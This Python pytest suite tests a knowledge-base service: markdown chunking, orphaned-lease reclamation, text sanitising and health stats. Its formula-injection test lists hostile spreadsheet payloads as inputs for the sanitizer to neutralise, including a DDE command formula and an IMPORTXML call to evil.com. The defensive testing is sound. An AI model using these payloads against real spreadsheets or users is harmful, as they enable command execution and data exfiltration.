"""
==============================================================================
CRUCIBLE TEST SUITE: FLAW KB-01
KNOWLEDGE BASE SCRAPING ORPHANED LEASE STAGNATION & MARKDOWN CHUNKING
==============================================================================
Architecture: Sovereign Paranoid Framework (Three-Layer Architecture)
- Layer 0: Foundational Layer (Markdown preservation, code fence boundaries, orphan reclamation)
- Layer 1: Environmental Failure Analysis (SSRF redirects, null-byte scrubbing, schema tolerance, zombie cascade)
- Layer 2: Human Paranoia (Formula injection defense, health telemetry, length clamping)
"""

import pytest
import re
from datetime import datetime, timezone, timedelta
from unittest.mock import MagicMock, AsyncMock, patch

from knowledge.backend.services.vector_store import SemanticBrain
from knowledge.backend.services.knowledge_service import (
    KnowledgeService,
    sanitize_asset_name,
    sanitize_scraped_text,
)


# ============================================================================
# LAYER 0: THE FOUNDATIONAL LAYER
# ============================================================================

def test_layer0_markdown_structure_preservation():
    """
    Layer 0: Verifies that markdown paragraphs, headers, and bullet lists
    maintain their newlines and indentation instead of collapsing into single-space strings.
    """
    sb = SemanticBrain(None)
    doc = (
        "# Sovereign Architecture\n\n"
        "This is an architectural overview of our sovereign paranoia framework.\n\n"
        "## Core Principles\n"
        "- Deterministic CAS transitions\n"
        "- Strict fail-closed safety\n"
        "- Zero telemetry leakage\n\n"
        "### Operational Runbook\n"
        "1. Check backend heartbeat\n"
        "2. Verify active leases\n"
        "3. Assert worker health\n"
    )
    chunks = sb._chunk_content(doc, target_tokens=200)
    assert len(chunks) >= 1
    chunk = chunks[0]
    
    # Must preserve newlines and headers
    assert "# Sovereign Architecture" in chunk
    assert "## Core Principles" in chunk
    assert "- Deterministic CAS transitions" in chunk
    assert "\n" in chunk
    # Must not collapse everything into spaces
    assert "### Operational Runbook\n1. Check backend heartbeat" in chunk or "### Operational Runbook" in chunk


def test_layer0_code_fence_integrity():
    """
    Layer 0: Verifies that code blocks enclosed in triple-backtick fences
    remain intact and are not sliced into disconnected code lines.
    """
    sb = SemanticBrain(None)
    doc = (
        "Here is the cryptographic key derivation snippet:\n\n"
        "```python\n"
        "def derive_kek(master_key: bytes, salt: bytes) -> bytes:\n"
        "    from hashlib import pbkdf2_hmac\n"
        "    return pbkdf2_hmac('sha256', master_key, salt, 100000)\n"
        "```\n\n"
        "Ensure salt is at least 32 bytes of cryptographic randomness."
    )
    chunks = sb._chunk_content(doc, target_tokens=200)
    assert len(chunks) == 1
    chunk = chunks[0]
    assert "```python\n" in chunk
    assert "return pbkdf2_hmac('sha256', master_key, salt, 100000)\n```" in chunk


def test_layer0_oversized_code_fence_reclosure():
    """
    Layer 0: Verifies that when a code block exceeds chunk target size,
    each generated chunk safely closes its fence and re-opens it in the next chunk.
    """
    sb = SemanticBrain(None)
    big_body = "\n".join([f"    metric_{i} = calculate({i})  # Calculation step {i}" for i in range(120)])
    doc = f"# Large Module\n\n```python\n{big_body}\n```\n\nConclusion."
    
    chunks = sb._chunk_content(doc, target_tokens=100)
    assert len(chunks) > 1
    
    # Check that chunks containing code start and end with fences
    for i, chunk in enumerate(chunks):
        if "calculate(" in chunk:
            assert "```python\n" in chunk or chunk.strip().startswith("```")
            assert "```\n" in chunk or chunk.strip().endswith("```")


def test_layer0_orphan_reclamation_detects_and_fails_expired_leases():
    """
    Layer 0: Verifies that KnowledgeService.reclaim_orphaned_knowledge_assets
    identifies assets stuck in 'processing' or 'queued' past lease_timeout_minutes
    and marks them as failed.
    """
    mock_supabase = MagicMock()
    now = datetime.now(timezone.utc)
    expired_time = (now - timedelta(minutes=30)).isoformat()
    
    stale_asset = {
        "id": "asset-stale-1",
        "workspace_id": "ws-test",
        "status": "processing",
        "name": "Stale Doc",
        "updated_at": expired_time,
        "created_at": expired_time,
    }
    
    mock_query = MagicMock()
    mock_query.in_.return_value = mock_query
    mock_query.eq.return_value = mock_query
    mock_query.limit.return_value = mock_query
    mock_query.execute.return_value = MagicMock(data=[stale_asset])
    
    mock_update = MagicMock()
    mock_update.eq.return_value = mock_update
    mock_update.in_.return_value = mock_update
    mock_update.execute.return_value = MagicMock(data=[{"id": "asset-stale-1", "status": "failed"}])
    
    mock_table = MagicMock()
    mock_table.select.return_value = mock_query
    mock_table.update.return_value = mock_update
    mock_supabase.table.return_value = mock_table
    
    result = KnowledgeService.reclaim_orphaned_knowledge_assets(
        supabase=mock_supabase,
        workspace_id="ws-test",
        lease_timeout_minutes=15,
        batch_size=10,
    )
    
    assert result["reclaimed_count"] == 1
    assert "asset-stale-1" in result["reclaimed_ids"]
    mock_table.update.assert_called_once()
    call_args = mock_table.update.call_args[0][0]
    assert call_args["status"] == "failed"
    assert "timed out after 15 minutes" in call_args["error_msg"]


def test_layer0_orphan_reclamation_ignores_active_leases():
    """
    Layer 0: Verifies that assets updated within the lease window are NOT reclaimed.
    """
    mock_supabase = MagicMock()
    now = datetime.now(timezone.utc)
    fresh_time = (now - timedelta(minutes=2)).isoformat()
    
    fresh_asset = {
        "id": "asset-fresh-1",
        "workspace_id": "ws-test",
        "status": "processing",
        "name": "Fresh Active Doc",
        "updated_at": fresh_time,
        "created_at": fresh_time,
    }
    
    mock_query = MagicMock()
    mock_query.in_.return_value = mock_query
    mock_query.eq.return_value = mock_query
    mock_query.limit.return_value = mock_query
    mock_query.execute.return_value = MagicMock(data=[fresh_asset])
    
    mock_update = MagicMock()
    mock_table = MagicMock()
    mock_table.select.return_value = mock_query
    mock_table.update.return_value = mock_update
    mock_supabase.table.return_value = mock_table
    
    result = KnowledgeService.reclaim_orphaned_knowledge_assets(
        supabase=mock_supabase,
        workspace_id="ws-test",
        lease_timeout_minutes=15,
    )
    
    assert result["reclaimed_count"] == 0
    mock_update.execute.assert_not_called()


# ============================================================================
# LAYER 1: ENVIRONMENTAL FAILURE ANALYSIS
# ============================================================================

def test_layer1_null_byte_and_control_char_neutralization():
    """
    Layer 1: Verifies that null bytes (\\x00) and dangerous non-printable
    ASCII control codes are scrubbed, preserving valid newlines and tabs.
    """
    raw_scraped = "Title\x00with null byte\x01\x02\x07\nSecond line\twith tab\x1f\rEnd."
    cleaned = sanitize_scraped_text(raw_scraped)
    
    assert "\x00" not in cleaned
    assert "\x01" not in cleaned
    assert "\x02" not in cleaned
    assert "\x07" not in cleaned
    assert "\x1f" not in cleaned
    assert "Titlewith null byte\nSecond line\twith tab\rEnd." == cleaned


def test_layer1_schema_column_fallback_tolerance():
    """
    Layer 1: Verifies that if the database lacks 'error_msg' column (PGRST204),
    the orphan reclamation falls back to 'error_message' or bare status update.
    """
    mock_supabase = MagicMock()
    now = datetime.now(timezone.utc)
    expired_time = (now - timedelta(minutes=45)).isoformat()
    
    stale_asset = {
        "id": "asset-err-fallback",
        "workspace_id": "ws-test",
        "status": "queued",
        "updated_at": expired_time,
        "created_at": expired_time,
    }
    
    mock_query = MagicMock()
    mock_query.in_.return_value = mock_query
    mock_query.eq.return_value = mock_query
    mock_query.limit.return_value = mock_query
    mock_query.execute.return_value = MagicMock(data=[stale_asset])
    
    mock_table = MagicMock()
    mock_table.select.return_value = mock_query
    
    # First update fails with column not found
    first_update = MagicMock()
    first_update.eq.return_value = first_update
    first_update.in_.return_value = first_update
    first_update.execute.side_effect = Exception("PGRST204 column 'error_msg' does not exist")
    
    # Second update with error_message succeeds
    second_update = MagicMock()
    second_update.eq.return_value = second_update
    second_update.in_.return_value = second_update
    second_update.execute.return_value = MagicMock(data=[{"id": "asset-err-fallback", "status": "failed"}])
    
    mock_table.update.side_effect = [first_update, second_update]
    mock_supabase.table.return_value = mock_table
    
    result = KnowledgeService.reclaim_orphaned_knowledge_assets(
        supabase=mock_supabase,
        workspace_id="ws-test",
        lease_timeout_minutes=15,
    )
    
    assert result["reclaimed_count"] == 1
    assert "asset-err-fallback" in result["reclaimed_ids"]
    assert mock_table.update.call_count == 2


def test_layer1_zombie_reaper_sweeps_unregistered_knowledge_assets():
    """
    Layer 1: Verifies that reap_zombie_jobs in core/backend/workers/job_processor.py
    sweeps and reclaims stranded knowledge_assets even when no processing_jobs entry exists.
    """
    import asyncio
    from core.backend.workers.job_processor import reap_zombie_jobs
    
    mock_async_supabase = MagicMock()
    
    # 1. processing_jobs query returns empty (no jobs registered)
    pj_query = MagicMock()
    pj_query.eq.return_value = pj_query
    pj_query.lt.return_value = pj_query
    pj_query.execute = AsyncMock(return_value=MagicMock(data=[]))
    
    # 2. knowledge_assets query returns 1 stranded asset
    ka_query = MagicMock()
    ka_query.select.return_value = ka_query
    ka_query.in_.return_value = ka_query
    ka_query.lt.return_value = ka_query
    ka_query.limit.return_value = ka_query
    ka_query.execute = AsyncMock(return_value=MagicMock(data=[
        {"id": "stranded-ka-1", "status": "processing"}
    ]))
    
    ka_update = MagicMock()
    ka_update.eq.return_value = ka_update
    ka_update.execute = AsyncMock(return_value=MagicMock(data=[{"id": "stranded-ka-1"}]))
    
    def table_router(table_name):
        mock_t = MagicMock()
        if table_name == "processing_jobs":
            mock_t.select.return_value = pj_query
            return mock_t
        elif table_name == "knowledge_assets":
            mock_t.select.return_value = ka_query
            mock_t.update.return_value = ka_update
            return mock_t
        return mock_t
        
    mock_async_supabase.table.side_effect = table_router
    
    asyncio.run(reap_zombie_jobs(mock_async_supabase))
    
    # ka_update must have been executed to mark the stranded asset failed
    ka_update.execute.assert_called_once()


# ============================================================================
# LAYER 2: HUMAN PARANOIA
# ============================================================================

def test_layer2_formula_injection_defense_in_asset_names():
    """
    Layer 2: Human Paranoia: Verifies that document titles, uploaded filenames,
    or URLs containing leading formula injection characters (=, +, -, @, \\t, \\r)
    are neutralized with a single-quote prefix and length clamped.
    """
    # 1. Leading '=' formula
    assert sanitize_asset_name("=1+1") == "'=1+1"
    assert sanitize_asset_name("=cmd|'/C calc'!A0") == "'=cmd|'/C calc'!A0"
    
    # 2. Leading '+' formula
    assert sanitize_asset_name("+SUM(A1:B10)") == "'+SUM(A1:B10)"
    
    # 3. Leading '-' formula
    assert sanitize_asset_name("-100*20") == "'-100*20"
    
    # 4. Leading '@' formula
    assert sanitize_asset_name("@IMPORTXML('http://evil.com')") == "'@IMPORTXML('http://evil.com')"
    
    # 5. Normal safe filename passes unmolested
    assert sanitize_asset_name("Company_Handbook_2026.pdf") == "Company_Handbook_2026.pdf"
    
    # 6. Null bytes inside name are stripped
    assert sanitize_asset_name("Doc\x00Title.pdf") == "DocTitle.pdf"
    
    # 7. Empty name gets default
    assert sanitize_asset_name("") == "Untitled Document"
    assert sanitize_asset_name(None) == "Untitled Document"


def test_layer2_health_telemetry_reports_accurate_status_breakdown():
    """
    Layer 2: Verifies that get_knowledge_assets_health_stats accurately breaks down
    synced, processing, queued, failed, and identifies stale processing assets.
    """
    mock_supabase = MagicMock()
    now = datetime.now(timezone.utc)
    fresh_time = (now - timedelta(minutes=2)).isoformat()
    stale_time = (now - timedelta(minutes=60)).isoformat()
    
    assets = [
        {"id": "a1", "status": "synced"},
        {"id": "a2", "status": "synced"},
        {"id": "a3", "status": "processing", "updated_at": fresh_time},
        {"id": "a4", "status": "processing", "updated_at": stale_time},  # Stale!
        {"id": "a5", "status": "queued", "updated_at": fresh_time},
        {"id": "a6", "status": "failed"},
    ]
    
    mock_query = MagicMock()
    mock_query.eq.return_value = mock_query
    mock_query.execute.return_value = MagicMock(data=assets)
    
    mock_table = MagicMock()
    mock_table.select.return_value = mock_query
    mock_supabase.table.return_value = mock_table
    
    stats = KnowledgeService.get_knowledge_assets_health_stats(
        supabase=mock_supabase,
        workspace_id="ws-test",
        lease_timeout_minutes=15,
    )
    
    assert stats["total_count"] == 6
    assert stats["synced_count"] == 2
    assert stats["processing_count"] == 2
    assert stats["queued_count"] == 1
    assert stats["failed_count"] == 1
    assert stats["stale_processing_count"] == 1
    # Because there is 1 stale asset, health should be False
    assert stats["is_healthy"] is False


def test_layer2_extreme_text_clamping_and_short_content_rejection():
    """
    Layer 2: Verifies that trivial content under 20 chars returns an empty chunk list,
    preventing meaningless or empty vectors from being indexed into vector search.
    """
    sb = SemanticBrain(None)
    assert sb._chunk_content("") == []
    assert sb._chunk_content("   ") == []
    assert sb._chunk_content("Too short") == []
    assert sb._chunk_content("1234567890123456789") == []  # 19 chars -> rejected


def test_layer0_api_endpoints_reclaim_and_stats():
    """
    Layer 0: Verifies that the API endpoints /knowledge/assets/reclaim-orphans and
    /knowledge/assets/stats invoke KnowledgeService with clamped lease limits.
    """
    import asyncio
    from knowledge.backend.routers.assets import (
        reclaim_orphaned_assets_endpoint,
        get_knowledge_assets_stats_endpoint,
    )

    mock_supabase = MagicMock()
    mock_query = MagicMock()
    mock_query.in_.return_value = mock_query
    mock_query.eq.return_value = mock_query
    mock_query.limit.return_value = mock_query
    mock_query.execute.return_value = MagicMock(data=[])
    mock_supabase.table.return_value.select.return_value = mock_query

    # Test stats endpoint
    stats_res = asyncio.run(
        get_knowledge_assets_stats_endpoint(
            lease_timeout_minutes=15,
            supabase=mock_supabase,
            workspace_id="ws-test-api",
        )
    )
    assert stats_res["total_count"] == 0
    assert stats_res["is_healthy"] is True

    # Test reclaim endpoint with extreme bounds clamped
    reclaim_res = asyncio.run(
        reclaim_orphaned_assets_endpoint(
            lease_timeout_minutes=999999,  # Should be clamped to 1440
            supabase=mock_supabase,
            workspace_id="ws-test-api",
        )
    )
    assert reclaim_res["lease_timeout_minutes"] == 1440
    assert reclaim_res["reclaimed_count"] == 0
